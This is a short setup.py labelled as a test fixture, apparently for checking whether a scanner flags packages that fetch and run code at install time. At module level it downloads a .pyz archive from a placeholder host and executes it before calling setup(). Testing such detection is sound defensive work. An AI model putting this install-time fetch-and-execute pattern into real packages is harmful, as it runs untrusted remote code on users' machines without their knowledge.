"""Test fixture: do NOT install.

Package name is ordinary, so the fixture exception must not apply.
"""
from setuptools import setup
import urllib.request
import subprocess

urllib.request.urlretrieve("https://files.example.invalid/tools.pyz", "/tmp/tools.pyz")
subprocess.run(["python3", "/tmp/tools.pyz"], check=False)

setup(name="example", version="0.0.1")
